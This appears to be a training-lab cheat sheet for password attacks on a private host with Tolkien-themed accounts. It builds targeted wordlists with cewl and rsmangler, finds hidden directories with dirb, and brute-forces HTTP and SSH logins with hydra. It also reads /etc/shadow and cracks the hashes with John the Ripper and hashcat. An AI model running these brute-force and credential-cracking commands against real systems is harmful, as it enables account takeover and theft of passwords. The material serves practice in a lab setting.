### Extract wordlist from web server biography

Example Commands:

* `cewl -d 1  -w samwisewordlist.txt http://10.0.5.21/bios/samwise`
* `cewl -d 1  -w frodowordlist.txt http://10.0.5.21/bios/frodo`
* `cewl -d 1  -w pippinwordlist.txt http://10.0.5.21/bios/pippin`
* `cewl -d 1  -w bilbowordlist.txt http://10.0.5.21/bios/bilbo`
* `-d` is the depth
* `-w` write the output to a file

### Use rsmangler to create potential password list

Example Commands:

* `rsmangler –file pippinlist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output pippinmangled.txt`
* `rsmangler –file frodolist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output frodomangled.txt`
* `rsmangler –file bilbolist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output bilbomangled.txt`
* `rsmangler –file samwiselist.txt -x 12 -m 9 -l -s -e -i -p -u -a –output samwisemangled.txt`
* `-x` max word length
* `-m` minimum word length
* `-l` lower case
* `-s` swap case of word
* `-e` add ed to end of word
* `-i` add ing to end of word
* `-p` permutate all words
* `-u` uppercase word
* `-a` create acronym of word

### Find out hidden website directories

Example Command:

* `dirb http://10.0.5.21/ -r`
* **-r** flag means run non-recursively

### Use hydra + mangled list to crack passwords

Example Commands:

* `hydra -l bilbo -P bilbomangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* `hydra -l frodo -P frodomangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* `hydra -l samwise -P samwisemangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* `hydra -l pippin -P pippinmangled.txt -s 80 -f 10.0.5.21 http-get /secret/`
* Note: make sure to use `capital P` in `-P` flag
* Go to the hidden directory `http://10.0.5.21/secret/` and a login prompt will appear. Test the credentials.

### User Hydra for Bruteforce SSH

Example Commands:

* `sudo hydra -l frodo.baggins -P frodomangled.txt 10.0.5.21 -t 6 ssh`
* `sudo hydra -l bilbo.baggins -P bilbomangled.txt 10.0.5.21 -t 6 ssh`
* `sudo hydra -l pippin.took -P pippinmangled.txt 10.0.5.21 -t 6 ssh`
* `-t` flag determines number of threads being used. More = faster.
* Notice users have different account structure (firstname.lastname) for accounts capable of SSH

## Cracking Hashes

First you need to have root access which can be done using ssh account bruteforce using hydra

* See the last 3 lines (users) in /etc/passwd: `cat /etc/passwd | tail -n 3`
* See the last 3 lines (users) in /etc/shadow: `cat /etc/shadow | tail -n 3`
* `/etc/shadow` contains the users' salted+hashed passwords
* Hashes are in the format of `$id$salt$encryption` The `$id` will tell you what hashing algorithm is being used
* ID to Hash Example:

$1 = MD5

$5 = SHA256

$6 = SHA512

* Note: A username will come before this format so, `username:$id$salt$encryption`

Prepare to use the John the Ripper (JtR) tool

* Use unshadow to properly combine the etcpasswd and etcshadow files so JtR can use it: `unshadow etc_passwd.txt etc_shadow.txt > /home/nicolas/unshadowed.txt`
* Gather smaller wordlists to potentially crack the hash: `grep -i gandalf /usr/share/wordlists/rockyou.txt > ~/small-rockyou.txt`
* You can use `>>` to append new potential passwords to this same small-rockyou.txt file. Make sure to switch the username that is being grep'd too. 
* Use JtR: `john –wordlist=~/small-rockyou.txt unshadowed.txt`
* Show results (cracked hashes): `john --show unshadowed.txt`

Reverse engineer the hash cracking process

* Start python CLI: `python3`
* Import crypt library: `import crypt`
* `print(crypt.crypt(‘plaintext_password’,’id+salt’))`
* The results should show a hash matching the original

Use alternative hash cracking tool Hashcat

* `hashcat -m 1800 -a 0 -o cracked.txt unshadowed.txt small-rockyou.txt`
* Pressing `s` can bring up the status of the running command
* Open results: `cat cracked.txt`





